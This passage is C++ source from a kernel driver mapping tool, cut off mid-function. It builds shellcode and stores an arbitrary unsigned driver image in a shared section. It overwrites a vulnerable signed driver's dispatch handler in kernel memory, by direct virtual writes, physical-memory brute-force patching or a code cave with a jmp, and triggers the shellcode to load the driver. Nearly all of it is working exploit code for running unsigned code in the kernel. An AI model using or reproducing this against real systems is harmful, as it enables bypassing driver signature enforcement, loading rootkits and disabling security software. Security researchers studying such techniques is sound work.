/*******************************************************************************
*
*  (C) COPYRIGHT AUTHORS, 2020 - 2026
*
*  TITLE:       DRVMAP.CPP
*
*  VERSION:     1.51
*
*  DATE:        14 Dec 2026
*
*  Driver mapping routines.
*
* THIS CODE AND INFORMATION IS PROVIDED "AS IS" WITHOUT WARRANTY OF
* ANY KIND, EITHER EXPRESSED OR IMPLIED, INCLUDING BUT NOT LIMITED
* TO THE IMPLIED WARRANTIES OF MERCHANTABILITY AND/OR FITNESS FOR A
* PARTICULAR PURPOSE.
*
*******************************************************************************/

#include "global.h"

/*
* KDUShowPayloadResult
*
* Purpose:
*
* Query and display shellcode result.
*
*/
VOID KDUShowPayloadResult(
    _In_ PKDU_CONTEXT Context,
    _In_ HANDLE SectionHandle,
    _In_ BOOL EventSignaled
)
{
    NTSTATUS ntStatus;
    ULONG payloadSize = 0;
    NTSTATUS payloadStatus;
    SIZE_T viewSize;
    ULONG_PTR payloadInformation;

    union {
        union {
            PAYLOAD_HEADER_V1* v1;
            PAYLOAD_HEADER_V2* v2;
            PAYLOAD_HEADER_V3* v3;
        } Version;
        PVOID Ref;
    } pvPayloadHead;

    pvPayloadHead.Ref = NULL;

    ScSizeOf(Context->ShellVersion, &payloadSize);
    viewSize = ALIGN_UP_BY(payloadSize, PAGE_SIZE);

    ntStatus = NtMapViewOfSection(SectionHandle,
        NtCurrentProcess(),
        &pvPayloadHead.Ref,
        0,
        PAGE_SIZE,
        NULL,
        &viewSize,
        ViewUnmap,
        0,
        PAGE_READONLY);

    if (!NT_SUCCESS(ntStatus) || pvPayloadHead.Ref == NULL) {
        supPrintfEvent(kduEventError,
            "[!] Cannot map shellcode section, NTSTATUS (%lX)\r\n", ntStatus);
        return;
    }

    //
    // IoStatus is at a version-independent offset.
    //
    payloadStatus = pvPayloadHead.Version.v1->IoStatus.Status;
    payloadInformation = pvPayloadHead.Version.v1->IoStatus.Information;

    supPrintfEvent(kduEventInformation,
        "[~] Shellcode result: NTSTATUS (0x%lX)\r\n", (ULONG)payloadStatus);

    switch (Context->ShellVersion) {

    case KDU_SHELLCODE_V2:
        supPrintfEvent(kduEventInformation,
            "[~] V2: status reports work item queuing, not payload completion\r\n");
        supPrintfEvent(kduEventInformation,
            "[~] System worker: 0x%p\r\n", (PVOID)payloadInformation);
        break;

    case KDU_SHELLCODE_V3:
        supPrintfEvent(kduEventInformation,
            "[~] V3: final stage result (driver object creation or DriverEntry)\r\n");
        break;

    case KDU_SHELLCODE_V4:
    case KDU_SHELLCODE_V1:
    default:
        supPrintfEvent(kduEventInformation,
            "[~] V1/V4: status reports system thread creation, not DriverEntry result\r\n");
        break;
    }

    if (payloadStatus == STATUS_UNSUCCESSFUL) {
        if (EventSignaled) {
            supPrintfEvent(kduEventWarning,
                "[~] Pre-map initializer, but stager signalled: it ran and failed before storing a result (section map or pool allocation)\r\n");
        }
        else {
            supPrintfEvent(kduEventInformation,
                "[~] Pre-map initializer, no signal: stager never ran, or failed to reference the payload section\r\n");
        }
    }

    NtUnmapViewOfSection(NtCurrentProcess(), pvPayloadHead.Ref);
}

/*
* KDUpFindCodeCave
*
* Purpose:
*
* Find a run of padding bytes inside the victim .text section large enough for the
* shellcode and not crossing a page boundary.
*
* Keeps neighbouring functions intact.
*
*/
BOOL KDUpFindCodeCave(
    _In_ PVOID ImageBase,
    _In_ ULONG NeedSize,
    _Out_ PULONG CaveOffset)
{
    ULONG sectionSize = 0, pass;
    PBYTE section;

    *CaveOffset = 0;
    if (ImageBase == NULL || NeedSize == 0)
        return FALSE;

    section = (PBYTE)ntsupLookupImageSectionByName(
        (CHAR*)TEXT_SECTION,
        TEXT_SECTION_LENGTH,
        ImageBase,
        &sectionSize);

    if (!section || sectionSize < NeedSize)
        return FALSE;

    // Prefer 0xCC (int3 fill, 0x0 as fallback).
    for (pass = 0; pass < 2; ++pass) {

        BYTE filler = (pass == 0) ? 0xCC : 0x00;
        ULONG run = 0, runStart = 0;

        for (ULONG i = 0; i < sectionSize; ++i) {

            if (section[i] == filler) {

                if (run == 0) runStart = i;
                ++run;

                if (run >= NeedSize) {

                    ULONG rva = (ULONG)((PBYTE)(section + runStart) - (PBYTE)ImageBase);
                    if (((rva & 0xfff) + NeedSize) <= PAGE_SIZE) {
                        *CaveOffset = rva;
                        return TRUE;
                    }
                    run = 0;
                }
            }
            else {
                run = 0;
            }
        }
    }
    return FALSE;
}

/*
* KDUStorePayloadInSection
*
* Purpose:
*
* Load input file as image, resolve import and store result in shared section.
*
*/
BOOL KDUStorePayloadInSection(
    _In_ PKDU_CONTEXT Context,
    _Out_ PHANDLE SectionHandle,
    _Out_ PSIZE_T ViewSize,
    _In_ PVOID ImageBase,
    _In_ ULONG_PTR KernelImage,
    _In_ ULONG_PTR KernelBase
)
{
    BOOL bSuccess = FALSE;
    NTSTATUS ntStatus = STATUS_UNSUCCESSFUL;
    HANDLE sectionHandle = NULL;
    PACL defaultAcl = NULL;
    PVOID pvSharedSection = NULL, dataPtr = NULL;

    PIMAGE_NT_HEADERS ntHeader;

    UNICODE_STRING uStr;
    OBJECT_ATTRIBUTES objAttr;
    PSECURITY_DESCRIPTOR sectionSD = NULL;

    UUID secUuid;
    WCHAR szName[100];

    union {
        union {
            PAYLOAD_HEADER_V1* v1;
            PAYLOAD_HEADER_V2* v2;
            PAYLOAD_HEADER_V3* v3;
        } Version;
        PVOID Ref;
    } pvPayloadHead;

    FUNCTION_ENTER_MSG(__FUNCTION__);

    *SectionHandle = NULL;
    *ViewSize = 0;

    do {

        SIZE_T cbPayloadHead;

        switch (Context->ShellVersion) {
        case KDU_SHELLCODE_V3:
            cbPayloadHead = sizeof(PAYLOAD_HEADER_V3);
            break;
        case KDU_SHELLCODE_V2:
            cbPayloadHead = sizeof(PAYLOAD_HEADER_V2);
            break;
        case KDU_SHELLCODE_V1:
        default:
            cbPayloadHead = sizeof(PAYLOAD_HEADER_V1);
            break;
        }

        //
        // Allocate space for header per version.
        //
        pvPayloadHead.Ref = supHeapAlloc(cbPayloadHead);
        if (pvPayloadHead.Ref == NULL) {

            supPrintfEvent(kduEventError,
                "[!] Error, payload header not allocated\r\n");

            break;
        }

        //
        // Create SD for section.
        //
        ntStatus = supCreateSystemAdminAccessSD(&sectionSD, &defaultAcl);
        if (!NT_SUCCESS(ntStatus)) {
            supShowHardError("[!] Error, shared section SD not allocated", ntStatus);
            break;
        }

        //
        // Create UUID.
        //
        if (RPC_S_OK != UuidCreate(&secUuid)) {
            supShowWin32Error("[!] Cannot allocate shared section UUID", GetLastError());
            break;
        }

        ntHeader = RtlImageNtHeader(ImageBase);

        //
        // Resolve import (ntoskrnl only).
        //
        ULONG isz = ntHeader->OptionalHeader.SizeOfImage;

        dataPtr = supHeapAlloc(isz);
        if (dataPtr) {
            RtlCopyMemory(dataPtr, ImageBase, isz);

            if (!supResolveKernelImport((ULONG_PTR)dataPtr, KernelImage, KernelBase)) {
                supPrintfEvent(kduEventError, "[!] Critical error during resolving ntoskrnl import, aborting operation\r\n");
                break;
            }

            supPrintfEvent(kduEventInformation, "[+] Ntoskrnl import for input driver has been resolved\r\n");
        }
        else {

            supPrintfEvent(kduEventError,
                "[!] Could not allocate memory for image\r\n");

            break;
        }

        //
        // Create shared section.
        //
        RtlSecureZeroMemory(szName, sizeof(szName));
        StringCchPrintf(szName, RTL_NUMBER_OF(szName),
            L"\\BaseNamedObjects\\{%08X-%04X-%04X-%02X%02X-%02X%02X%02X%02X%02X%02X}",
            secUuid.Data1, secUuid.Data2, secUuid.Data3,
            secUuid.Data4[0],
            secUuid.Data4[1],
            secUuid.Data4[2],
            secUuid.Data4[3],
            secUuid.Data4[4],
            secUuid.Data4[5],
            secUuid.Data4[6],
            secUuid.Data4[7]);

        RtlInitUnicodeString(&uStr, szName);
        InitializeObjectAttributes(&objAttr, &uStr, OBJ_CASE_INSENSITIVE, NULL, sectionSD);

        LARGE_INTEGER liSectionSize;
        SIZE_T viewSize = ALIGN_UP_BY(isz + cbPayloadHead, PAGE_SIZE);

        liSectionSize.QuadPart = viewSize;
        *ViewSize = viewSize;

        ntStatus = NtCreateSection(&sectionHandle,
            SECTION_ALL_ACCESS,
            &objAttr,
            &liSectionSize,
            PAGE_READWRITE,
            SEC_COMMIT,
            NULL);

        if (!NT_SUCCESS(ntStatus)) {
            supShowHardError("[!] Error, cannot create shared section", ntStatus);
            break;
        }

        ntStatus = NtMapViewOfSection(sectionHandle,
            NtCurrentProcess(),
            &pvSharedSection,
            0,
            PAGE_SIZE,
            NULL,
            &viewSize,
            ViewUnmap,
            MEM_TOP_DOWN,
            PAGE_READWRITE);

        if (NT_SUCCESS(ntStatus)) {

            printf_s("[+] Resolving payload import\r\n");

            if (ScResolveImportForPayload(
                Context->ShellVersion,
                pvPayloadHead.Ref,
                KernelImage,
                KernelBase))
            {
                EncodeBuffer(dataPtr, isz, Context->EncryptKey);

                switch (Context->ShellVersion) {
                case KDU_SHELLCODE_V3:
                    pvPayloadHead.Version.v3->ImageSize = isz;
                    break;
                case KDU_SHELLCODE_V2:
                    pvPayloadHead.Version.v2->ImageSize = isz;
                    break;
                case KDU_SHELLCODE_V1:
                default:
                    pvPayloadHead.Version.v1->ImageSize = isz;
                    break;
                }

                //
                // This field is version independent.
                //
                pvPayloadHead.Version.v1->IoStatus.Status = STATUS_UNSUCCESSFUL;

                if (!ScStoreVersionSpecificData(Context, pvPayloadHead.Ref)) {

                    supPrintfEvent(kduEventError,
                        "[!] Error, cannot store additional data for shellcode\r\n");

                    break;
                }

                RtlCopyMemory(pvSharedSection, pvPayloadHead.Ref, cbPayloadHead);
                RtlCopyMemory(RtlOffsetToPointer(pvSharedSection, cbPayloadHead), dataPtr, isz);

                NtUnmapViewOfSection(NtCurrentProcess(), pvSharedSection);
                *SectionHandle = sectionHandle;
                bSuccess = TRUE;
            }
            else {

                supPrintfEvent(kduEventError,
                    "[!] Error, resolving additional import failed\r\n");

            }

        }
        else {
            supShowHardError("[!] Error, shared section not mapped", ntStatus);
        }

    } while (FALSE);

    SetLastError(RtlNtStatusToDosError(ntStatus));

    if (dataPtr) supHeapFree(dataPtr);
    if (sectionSD) supHeapFree(sectionSD);
    if (pvPayloadHead.Ref) supHeapFree(pvPayloadHead.Ref);
    if (defaultAcl) supHeapFree(defaultAcl);

    if (bSuccess == FALSE) {

        if (pvSharedSection) NtUnmapViewOfSection(NtCurrentProcess(), pvSharedSection);
        if (sectionHandle) NtClose(sectionHandle);

    }

    FUNCTION_LEAVE_MSG(__FUNCTION__);

    return bSuccess;
}

/*
* KDUSetupShellCode
*
* Purpose:
*
* Construct shellcode data, init code.
*
*/
PVOID KDUSetupShellCode(
    _In_ PKDU_CONTEXT Context,
    _In_ PVOID ImageBase,
    _Out_ PHANDLE SectionHandle)
{
    NTSTATUS ntStatus;
    ULONG procSize = 0;
    SIZE_T viewSize = 0;
    HANDLE sectionHandle = NULL;
    UNICODE_STRING ustr;

    ULONG_PTR KernelBase, KernelImage = 0;

    PVOID pvShellCode = NULL;

    WCHAR szNtOs[MAX_PATH * 2];

    FUNCTION_ENTER_MSG(__FUNCTION__);

    *SectionHandle = NULL;

    do {

        KernelBase = Context->NtOsBase;
        if (KernelBase == 0) {

            supPrintfEvent(kduEventError,
                "[!] Cannot query ntoskrnl loaded base, abort\r\n");

            break;
        }

        printf_s("[+] Loaded ntoskrnl base 0x%llX\r\n", KernelBase);

        //
        // Preload ntoskrnl.exe
        //
        _strcpy(szNtOs, USER_SHARED_DATA->NtSystemRoot);
        _strcat(szNtOs, L"\\system32\\ntoskrnl.exe");

        RtlInitUnicodeString(&ustr, szNtOs);
        ntStatus = LdrLoadDll(NULL, NULL, &ustr, (PVOID*)&KernelImage);

        if ((!NT_SUCCESS(ntStatus)) || (KernelImage == 0)) {
            supShowHardError("[!] Error while loading ntoskrnl.exe", ntStatus);
            break;
        }

        printf_s("[+] Ntoskrnl.exe mapped at 0x%llX\r\n", KernelImage);
        Context->NtOsMappedBase = KernelImage;

        //
        // Prepare and store payload for later shellcode use.
        //
        if (!KDUStorePayloadInSection(Context,
            &sectionHandle,
            &viewSize,
            ImageBase,
            KernelImage,
            KernelBase))
        {

            supPrintfEvent(kduEventError,
                "[!] Error while mapping payload, abort\r\n");

            break;
        }

        *SectionHandle = sectionHandle;

        //
        // Allocate shellcode.
        //
        pvShellCode = ScAllocate(Context->ShellVersion,
            sectionHandle,
            viewSize,
            KernelImage,
            KernelBase,
            Context->MemoryTag,
            &procSize);

        if (pvShellCode == NULL)
            break;

        if (procSize == 0) {

            supPrintfEvent(kduEventError,
                "[!] Unexpected shellcode procedure size, abort\r\n");

            ScFree(pvShellCode, ScSizeOf(Context->ShellVersion, NULL));
            pvShellCode = NULL;
            break;
        }

        printf_s("[+] Bootstrap code size = 0x%lX\r\n", procSize);

    } while (FALSE);

    FUNCTION_LEAVE_MSG(__FUNCTION__);

    return pvShellCode;
}

/*
* KDUPagePatchCallback
*
* Purpose:
*
* Patch dispatch pages in physical memory.
*
*/
BOOL WINAPI KDUPagePatchCallback(
    _In_ ULONG_PTR Address,
    _In_ PVOID UserContext)
{
    BOOL bIoResult;
    PKDU_PHYSMEM_ENUM_PARAMS Params = (PKDU_PHYSMEM_ENUM_PARAMS)UserContext;

    provReadPhysicalMemory ReadPhysicalMemory = Params->ReadPhysicalMemory;
    provWritePhysicalMemory WritePhysicalMemory = Params->WritePhysicalMemory;

    ULONG_PTR targetAddress = 0;

    PVOID dispatchSignature = Params->DispatchSignature;
    ULONG signatureSize = Params->DispatchSignatureLength;
    ULONG dispatchPageOffset = Params->DispatchHandlerPageOffset;

    BYTE buffer[PAGE_SIZE];

    //
    // Signature must fit inside the page buffer.
    //
    if ((SIZE_T)dispatchPageOffset + signatureSize > PAGE_SIZE)
        return FALSE;

    RtlSecureZeroMemory(&buffer, sizeof(buffer));

    if (ReadPhysicalMemory(Params->DeviceHandle,
        Address,
        &buffer,
        PAGE_SIZE))
    {
        if (signatureSize == RtlCompareMemory(dispatchSignature,
            RtlOffsetToPointer(buffer, dispatchPageOffset),
            signatureSize))
        {
            printf_s("\t-> Found page with code at address 0x%llX\r\n", Address);
            Params->ccPagesFound += 1;

            if ((SIZE_T)dispatchPageOffset + (SIZE_T)Params->cbPayload > PAGE_SIZE) {

                unsigned char jmpcode[] = { 0xe9, 0x0, 0x0, 0x0, 0x0 };

                *(PULONG)&jmpcode[1] = Params->JmpAddress;

                printf_s("\t--> Setting jump[%lX][%lX] at address 0x%llX\r\n",
                    jmpcode[0],
                    *(PULONG)&jmpcode[1],
                    Address + dispatchPageOffset);

                targetAddress = Address + dispatchPageOffset;

                bIoResult = WritePhysicalMemory(Params->DeviceHandle,
                    targetAddress,
                    jmpcode,
                    sizeof(jmpcode));

                if (bIoResult) {

                    printf_s("\t--> Memory has been modified at address 0x%llX\r\n", Address + dispatchPageOffset);
                    printf_s("\t--> Overwriting page at address 0x%llX\r\n", Address);

                    targetAddress = Address;

                    bIoResult = WritePhysicalMemory(Params->DeviceHandle,
                        targetAddress,
                        Params->pvPayload,
                        Params->cbPayload);

                }

            }
            else {

                targetAddress = Address + dispatchPageOffset;

                bIoResult = WritePhysicalMemory(Params->DeviceHandle,
                    targetAddress,
                    Params->pvPayload,
                    Params->cbPayload);

            }

            if (bIoResult) {
                Params->ccPagesModified += 1;
                printf_s("\t--> Memory has been modified at address 0x%llX\r\n", targetAddress);
            }
            else {
                supPrintfEvent(kduEventError,
                    "Could not modify memory at address 0x%llX\r\n", targetAddress);
            }

        }
    }

    return FALSE;
}

/*
* KDUDriverMapInit
*
* Purpose:
*
* Allocate shellcode structure and create sync event.
*
*/
BOOL KDUDriverMapInit(
    _In_ PKDU_CONTEXT Context,
    _In_ PVOID ImageBase,
    _Out_ PVOID* ShellCode,
    _Out_ PHANDLE SectionHandle,
    _Out_ PHANDLE SyncEventHandle
)
{
    PVOID pvShellCode;
    HANDLE sectionHandle = NULL, readyEventHandle;

    *ShellCode = NULL;
    *SectionHandle = NULL;
    *SyncEventHandle = NULL;

    pvShellCode = KDUSetupShellCode(Context, ImageBase, &sectionHandle);
    if (pvShellCode == NULL) {

        supPrintfEvent(kduEventError,
            "[!] Error while building shellcode, abort\r\n");

        if (sectionHandle) {
            NtClose(sectionHandle);
            sectionHandle = NULL;
        }

        return FALSE;
    }

    readyEventHandle = ScCreateReadyEvent(Context->ShellVersion, pvShellCode);
    if (readyEventHandle == NULL) {

        supPrintfEvent(kduEventError,
            "[!] Error building the ready event handle, abort\r\n");

        ScFree(pvShellCode, ScSizeOf(Context->ShellVersion, NULL));

        if (sectionHandle) {
            NtClose(sectionHandle);
            sectionHandle = NULL;
        }

        return FALSE;
    }

    *ShellCode = pvShellCode;
    *SectionHandle = sectionHandle;
    *SyncEventHandle = readyEventHandle;

    return TRUE;
}

/*
* KDUpMapDriverPhysicalTranslate
*
* Purpose:
*
* Process shellcode write through physical memory address translation.
*
*/
BOOL KDUpMapDriverPhysicalTranslate(
    _In_ PKDU_CONTEXT Context,
    _In_ PVOID ScBuffer,
    _In_ ULONG ScSize,
    _In_ HANDLE ScSectionHandle,
    _In_ HANDLE ReadyEventHandle,
    _In_ PVICTIM_IMAGE_INFORMATION VictimImageInformation,
    _In_ ULONG_PTR TargetAddress
)
{
    BOOL bSuccess = FALSE;
    HANDLE deviceHandle = Context->DeviceHandle;
    HANDLE victimDeviceHandle = NULL;
    KDU_PROVIDER* prov = Context->Provider;
    KDU_VICTIM_PROVIDER* victimProv = Context->Victim;

    provReadKernelVM ReadKernelVM = prov->Callbacks.ReadKernelVM;
    provWriteKernelVM WriteKernelVM = prov->Callbacks.WriteKernelVM;

    ULONG_PTR stagerAddress = TargetAddress;
    BOOL entryIsJmp = FALSE;
    BOOL wroteStager = FALSE, wroteEntry = FALSE;

    //
    // If the shellcode would cross a page at the dispatch, park it at the head of that
    // page and leave a 5-byte jmp at the dispatch. Otherwise write it at the dispatch.
    //
    if ((SIZE_T)VictimImageInformation->DispatchPageOffset + ScSize > PAGE_SIZE) {
        stagerAddress = TargetAddress - VictimImageInformation->DispatchPageOffset;
        entryIsJmp = TRUE;
    }

    //
    // rel32 derived from real addresses (independent of the JumpValue field).
    //
    BYTE jmpcode[5] = { 0xE9, 0, 0, 0, 0 };
    *(LONG*)&jmpcode[1] = (LONG)(stagerAddress - TargetAddress - 5);

    //
    // Archive exactly the regions that will be written.
    //
    BYTE  originalEntryJmp[5] = { 0 };
    PVOID originalStager = NULL, originalEntry = NULL;
    BOOL  haveEntryJmp = FALSE, haveStager = FALSE, haveEntry = FALSE;

    if (entryIsJmp) {

        haveEntryJmp = ReadKernelVM(deviceHandle,
            TargetAddress,
            originalEntryJmp,
            sizeof(originalEntryJmp)) != FALSE;

        originalStager = supHeapAlloc(ScSize);
        if (originalStager) {
            haveStager = ReadKernelVM(deviceHandle,
                stagerAddress,
                originalStager,
                ScSize) != FALSE;
        }
    }
    else {
        originalEntry = supHeapAlloc(ScSize);
        if (originalEntry) {
            haveEntry = ReadKernelVM(deviceHandle,
                TargetAddress,
                originalEntry,
                ScSize) != FALSE;
        }
    }

    //
    // No rollback possible if we couldn't archive - refuse to patch.
    //
    if (entryIsJmp ? (!haveEntryJmp || !haveStager) : !haveEntry) {
        supPrintfEvent(kduEventError, "[!] Cannot archive original victim bytes, refusing to patch\r\n");
        if (originalStager)
            supHeapFree(originalStager);
        if (originalEntry)
            supHeapFree(originalEntry);
        return FALSE;
    }

    do {

        if (entryIsJmp) {
            printf_s("[~] Shellcode overlaps page boundary, stager goes to 0x%llX\r\n", stagerAddress);
            if (!WriteKernelVM(deviceHandle, TargetAddress, jmpcode, sizeof(jmpcode))) {
                supPrintfEvent(kduEventError, "[!] Error writing kernel memory, abort\r\n");
                break;
            }

            wroteEntry = TRUE;
        }

        //
        // Write shellcode.
        //
        printf_s("[+] Writing shellcode at 0x%llX address with size 0x%lX\r\n", stagerAddress, ScSize);
        if (!WriteKernelVM(deviceHandle, stagerAddress, ScBuffer, ScSize)) {
            supPrintfEvent(kduEventError, "[!] Error writing kernel memory, abort\r\n");
            break;
        }

        wroteStager = TRUE;

        //
        // Verify shellcode write.
        //
        PVOID verifyBuffer = supHeapAlloc(ScSize);
        if (verifyBuffer == NULL) {
            supPrintfEvent(kduEventError, "[!] Cannot allocate verify buffer, abort\r\n");
            break;
        }

        BOOL verified = ReadKernelVM(deviceHandle,
            stagerAddress,
            verifyBuffer,
            ScSize) && RtlCompareMemory(verifyBuffer, ScBuffer, ScSize) == ScSize;

        supHeapFree(verifyBuffer);

        if (!verified) {
            supPrintfEvent(kduEventError,
                "[!] Shellcode readback mismatch at 0x%llX, refusing to execute\r\n", stagerAddress);
            break;
        }

        //
        // Verify the entry jmp too (if set).
        //
        if (entryIsJmp) {
            BYTE check[5];
            if (!ReadKernelVM(deviceHandle, TargetAddress, check, sizeof(check)) ||
                RtlCompareMemory(check, jmpcode, sizeof(check)) != sizeof(check))
            {
                supPrintfEvent(kduEventError, "[!] Entry jmp readback mismatch, refusing to execute\r\n");
                break;
            }
        }

        printf_s("[+] Executing shellcode\r\n");
        VpExecutePayload(victimProv, &victimDeviceHandle);
        if (victimDeviceHandle == NULL)
            supPrintfEvent(kduEventError, "[!] Victim device open failed, stager never invoked\r\n");

        if (WaitForSingleObject(ReadyEventHandle, KDU_SHELLCODE_TIMEOUT_MS) != WAIT_OBJECT_0) {

            supPrintfEvent(kduEventError,
                "[!] Shellcode did not trigger the event within %lu ms.\r\n", (ULONG)KDU_SHELLCODE_TIMEOUT_MS);
            printf_s("[!] Payload result as left by the shellcode:\r\n");

        }
        else {
            bSuccess = TRUE;
        }

        KDUShowPayloadResult(Context, ScSectionHandle, bSuccess);


    } while (FALSE);

    //
    // Restore only what was written.
    //
    if (!bSuccess) {
        if (wroteStager || wroteEntry) {

            BOOL restored = TRUE;

            if (wroteEntry && haveEntryJmp) {
                restored &= WriteKernelVM(deviceHandle,
                    TargetAddress,
                    originalEntryJmp,
                    sizeof(originalEntryJmp));
            }
            if (entryIsJmp && wroteStager && haveStager) {
                restored &= WriteKernelVM(deviceHandle,
                    stagerAddress,
                    originalStager,
                    ScSize);
            }
            if (!entryIsJmp && wroteStager && haveEntry) {
                restored &= WriteKernelVM(deviceHandle,
                    TargetAddress,
                    originalEntry,
                    ScSize);
            }

            printf_s(restored ? "[+] Victim bytes restored after failure\r\n" : "[!] Could not restore victim bytes, expect instability\r\n");
        }
    }

    //
    // Cleanup.
    //
    if (originalStager)
        supHeapFree(originalStager);
    if (originalEntry)
        supHeapFree(originalEntry);

    if (victimDeviceHandle) {
        NtClose(victimDeviceHandle);
        victimDeviceHandle = NULL;
    }

    return bSuccess;
}

/*
* KDUpMapDriverPhysicalBruteForce
*
* Purpose:
*
* Process shellcode write through physical memory bruteforce.
*
*/
BOOL KDUpMapDriverPhysicalBruteForce(
    _In_ PKDU_CONTEXT Context,
    _In_ PVOID ScBuffer,
    _In_ ULONG ScSize,
    _In_ HANDLE ScSectionHandle,
    _In_ HANDLE ReadyEventHandle,
    _In_ PKDU_PHYSMEM_ENUM_PARAMS EnumParams
)
{
    BOOL bSuccess = FALSE;
    KDU_VICTIM_PROVIDER* victimProv = Context->Victim;
    HANDLE victimDeviceHandle = NULL;

    EnumParams->bWrite = TRUE;
    EnumParams->ccPagesFound = 0;
    EnumParams->ccPagesModified = 0;
    EnumParams->pvPayload = ScBuffer;
    EnumParams->cbPayload = ScSize;

    supPrintfEvent(kduEventInformation,
        "[+] Looking for %ws driver dispatch memory pages, please wait\r\n", victimProv->Name);

    if (supEnumeratePhysicalMemory(KDUPagePatchCallback, EnumParams)) {

        printf_s("[+] Number of pages found: %llu, modified: %llu\r\n",
            EnumParams->ccPagesFound,
            EnumParams->ccPagesModified);

        //
        // Execute shellcode.
        //
        printf_s("[+] Executing shellcode\r\n");
        VpExecutePayload(victimProv, &victimDeviceHandle);

        //
        // Wait for the shellcode to trigger the event
        //
        if (WaitForSingleObject(ReadyEventHandle, KDU_SHELLCODE_TIMEOUT_MS) != WAIT_OBJECT_0) {
            supPrintfEvent(kduEventError,
                "[!] Shellcode did not trigger the event within %lu ms.\r\n", (ULONG)KDU_SHELLCODE_TIMEOUT_MS);
        }
        else
        {
            bSuccess = TRUE;
        }

        KDUShowPayloadResult(Context, ScSectionHandle, bSuccess);

    }
    else {
        supPrintfEvent(kduEventError, "[!] Failed to enumerate physical memory.\r\n");
    }

    //
    // Ensure victim handle is closed.
    //
    if (victimDeviceHandle) {
        NtClose(victimDeviceHandle);
        victimDeviceHandle = NULL;
    }

    return bSuccess;
}

/*
* KDUpMapDriverDirectVM
*
* Purpose:
*
* Process shellcode write through direct virtual memory write primitive.
*
*/
BOOL KDUpMapDriverDirectVM(
    _In_ PKDU_CONTEXT Context,
    _In_ PVOID ScBuffer,
    _In_ ULONG ScSize,
    _In_ HANDLE ScSectionHandle,
    _In_ HANDLE ReadyEventHandle,
    _In_ ULONG_PTR TargetAddress,
    _In_ ULONG_PTR StagerAddress
)
{
    BOOL bSuccess = FALSE;

    BOOL usingCave = (StagerAddress != TargetAddress);
    BOOL wroteStager = FALSE, wroteEntryJmp = FALSE;

    KDU_PROVIDER* prov = Context->Provider;
    KDU_VICTIM_PROVIDER* victimProv = Context->Victim;
    HANDLE victimDeviceHandle = NULL;

    provReadKernelVM ReadKernelVM = prov->Callbacks.ReadKernelVM;
    provWriteKernelVM WriteKernelVM = prov->Callbacks.WriteKernelVM;

    //
    // Archive exactly what will be overwritten:
    //   cave mode   -> 5 entry bytes + ScSize cave bytes
    //   legacy mode -> ScSize entry bytes
    //
    BYTE  originalEntryJmp[5] = { 0 };
    PVOID originalStager = NULL, originalEntry = NULL;
    BOOL  haveEntryJmp = FALSE, haveStager = FALSE, haveEntry = FALSE;
    BYTE  jmpcode[5] = { 0xE9, 0x00, 0x00, 0x00, 0x00 };

    if (usingCave) {
        *(LONG*)&jmpcode[1] = (LONG)(StagerAddress - TargetAddress - 5);

        haveEntryJmp = ReadKernelVM(Context->DeviceHandle,
            TargetAddress,
            originalEntryJmp,
            sizeof(originalEntryJmp)) != FALSE;

        originalStager = supHeapAlloc(ScSize);
        if (originalStager) {
            haveStager = ReadKernelVM(Context->DeviceHandle,
                StagerAddress,
                originalStager,
                ScSize) != FALSE;
        }
    }
    else {
        originalEntry = supHeapAlloc(ScSize);
        if (originalEntry) {
            haveEntry = ReadKernelVM(Context->DeviceHandle,
                TargetAddress,
                originalEntry,
                ScSize) != FALSE;
        }
    }

    //
    // No rollback possible if we couldn't archive - refuse to patch.
    //
    if (usingCave ? (!haveEntryJmp || !haveStager) : !haveEntry) {
        supPrintfEvent(kduEventError, "[!] Cannot archive original victim bytes, refusing to patch\r\n");
        if (originalStager) 
            supHeapFree(originalStager);
        if (originalEntry)  
            supHeapFree(originalEntry);

        return FALSE; 
    }

    do {

        if (!WriteKernelVM(Context->DeviceHandle,
            StagerAddress,
            ScBuffer,
            ScSize))
        {
            supPrintfEvent(kduEventError, "[!] Error writing shellcode to the target driver, abort\r\n");
            break;
        }

        wroteStager = TRUE;

        if (usingCave) {
            printf_s("[+] Patching victim entry 0x%llX -> stager 0x%llX (jmp rel32 %ld)\r\n",
                TargetAddress, StagerAddress, *(LONG*)&jmpcode[1]);

            if (!WriteKernelVM(Context->DeviceHandle,
                TargetAddress,
                jmpcode,
                sizeof(jmpcode)))
            {
                supPrintfEvent(kduEventError, "[!] Error patching victim entry point, abort\r\n");
                break;
            }

            wroteEntryJmp = TRUE;
        }

        //
        // Fail-closed verification.
        //
        PVOID verifyBuffer = supHeapAlloc(ScSize);
        if (verifyBuffer == NULL) {
            supPrintfEvent(kduEventError, "[!] Cannot allocate verify buffer, abort\r\n");
            break;
        }

        BOOL verified = ReadKernelVM(Context->DeviceHandle,
            StagerAddress,
            verifyBuffer,
            ScSize) && RtlCompareMemory(verifyBuffer, ScBuffer, ScSize) == ScSize;

        supHeapFree(verifyBuffer);

        if (!verified) {
            supPrintfEvent(kduEventError,
                "[!] Shellcode readback mismatch at 0x%llX, refusing to execute\r\n", StagerAddress);
            break;
        }

        if (usingCave) {

            BYTE check[5];
            if (!ReadKernelVM(Context->DeviceHandle,
                TargetAddress,
                check,
                sizeof(check)) || RtlCompareMemory(check, jmpcode, sizeof(check)) != sizeof(check))
            {
                supPrintfEvent(kduEventError, "[!] Entry jmp readback mismatch, refusing to execute\r\n");
                break;
            }
        }

        printf_s("[+] Driver handler code modified\r\n");
        printf_s("[+] Executing shellcode\r\n");
        VpExecutePayload(victimProv, &victimDeviceHandle);

        if (victimDeviceHandle == NULL)
            supPrintfEvent(kduEventError, "[!] Victim device open failed, stager never invoked\r\n");

        if (WAIT_OBJECT_0 != WaitForSingleObject(ReadyEventHandle, KDU_SHELLCODE_TIMEOUT_MS)) {
            supPrintfEvent(kduEventError,
                "[!] Shellcode did not trigger the event within %lu ms.\r\n", (ULONG)KDU_SHELLCODE_TIMEOUT_MS);
            printf_s("[!] Payload result as left by the shellcode:\r\n");
        }
        else {
            bSuccess = TRUE;
        }

        KDUShowPayloadResult(Context, ScSectionHandle, bSuccess);

    } while (FALSE);

    //
    // Restore only bytes actually written, at their exact granularity.
    //
    if (!bSuccess && (wroteStager || wroteEntryJmp)) {

        BOOL restored = TRUE;
        if (wroteEntryJmp && haveEntryJmp) {
            restored &= WriteKernelVM(Context->DeviceHandle,
                TargetAddress,
                originalEntryJmp,
                sizeof(originalEntryJmp));
        }
        if (usingCave && wroteStager && haveStager) {
            restored &= WriteKernelVM(Context->DeviceHandle,
                StagerAddress,
                originalStager,
                ScSize);
        }
        if (!usingCave && wroteStager && haveEntry) {
            restored &= WriteKernelVM(Context->DeviceHandle,
                TargetAddress,
